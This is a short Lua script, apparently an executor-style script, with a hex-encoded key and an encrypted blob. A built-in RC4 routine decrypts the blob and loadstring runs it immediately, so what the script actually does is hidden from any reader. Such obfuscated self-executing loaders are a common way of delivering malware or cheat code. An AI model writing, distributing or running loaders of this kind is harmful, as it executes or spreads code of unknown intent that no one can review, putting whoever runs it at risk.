--[[ ⚓ El Capitan on top ]]
local k="a4b5cb4f60014b4bfb153a0818bd8a59748b1f36f8695e2362f59bdd58031f83"
local d="25e650d267f036b4f84f0bb96f3c5f9bc377e7ea68b8a80d318e79dbc6b547c5daac15883c5cbf7ca2c54073aa88414ab17bf155df05afd2dfeba2ccff354a6f16ee7210af9c67d221cd322c1685a49845ae85f9a4c790f23dcd24a7eb5567bd6dc4d21f5c3a5ed3481790cc174842840cd86821cdbbbae32c7f4576b120d17466a6214626a41a37b036c2c701ca8ecaee7de4efd60615a6fd0173b3ed12ef58f0cce1843ba45d67adb8355852b847b1772dc279ae02eb78bdb3293c993873fb5964da620260c363fef3593486b6ddcb21a8f8fabe3645b65045ac8b6ee05e849b0ae6ae6874c97e79638cbf6079a427977409859514879ec3d038763fad1b2cba4f616a471c27f82a11c3d5212078409d91ea224800e90c465caa420814621cca6918c5788502e9f5eeed0e5fcf3fbb13bf7ed23f23252166727061720887911d9efc8e4ef92152ebd44b6c2377f1277841c1754cb9f1f475572d2fc4e222d6267dfd15fb756bf8adb4000fcdebe735fa8d808e9d4e598b5d752e6c950de0f5ce56521de4572fe3c6ac9182ff9b0ccc0473e5e121dd6dce42a4e5193aee5ca96255007c0086f79d88636ff7f804033be033f89a5c06ab954be332007dfb4e2a3ec01d7768a79f45569a35b52423eca504b1b30b8812477957406783e16ed893be7e2cf5993ab782dc0f2901d51d2c4bb00ef4ba9a4732eafb3214695d8152bfeaa86db7f20146def8af053a1bcd475cc1127dab8cf3ddd0fbff2edcc51e471f3543278edae15d9b7a3c35719f924abe48a6ccd1a51e1311f0ba0b7503e6746c5fbe9c2f6e93a307746b0ccb24d6b97af6573fe1cb1388efdc92a89d3e8b81"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
